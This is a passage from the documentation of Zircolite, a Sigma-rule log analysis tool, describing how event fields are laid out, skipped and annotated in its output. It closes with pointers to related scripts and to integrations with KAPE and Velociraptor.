  on Windows and Linux, the common Security, System and PowerShell events, Defender
  detections, BITS jobs, remote desktop sessions, and auditd's SYSCALL, EXECVE and account
  records. Each shipped layout sets a `title`, which supplies `EventTitle` for an
  [all-events timeline](Usage.md#all-events-timeline).
- **Skip list.** Fields that describe the log rather than the activity, omitted from
  `ExtraFields` and from `Details` when no layout matches (a field explicitly named in a
  matching layout's `show` list still appears in `Details`). A field another column of the
  profile shows is left out the same way, and any field whose value is empty is omitted
  from both columns.
- **Value maps.** After a mapped value, `Details` and `ExtraFields` add its meaning in
  brackets: `LogonType: 3 (Network)`, `Status: 0xc000006a (wrong password)`. The value itself
  never changes, and rules always see it as logged. Quote a value YAML would read otherwise:
  `0x18` unquoted is the number 24, and `no` is `false`.
- **Errors.** A wrong key stops the run before any log is read, and the message names it, as
  in `details.layouts[3].show must be a non-empty list`.

## Other tools

The repository's own scripts, for the SigmaHQ regression suite and the
[benchmarks](Benchmark.md), are documented in
[`tools/README.md`](https://github.com/wagga40/Zircolite/tree/master/tools).

Zircolite also runs inside:

- [KAPE](https://www.kroll.com/en/services/cyber-risk/incident-response-litigation-support/kroll-artifact-parser-extractor-kape),
  through a [module](https://github.com/EricZimmerman/KapeFiles/tree/master/Modules/Apps/GitHub);
- [Velociraptor](https://github.com/Velocidex/velociraptor), through an
  [artifact](https://docs.velociraptor.app/exchange/artifacts/pages/windows.eventlogs.zircolite/).
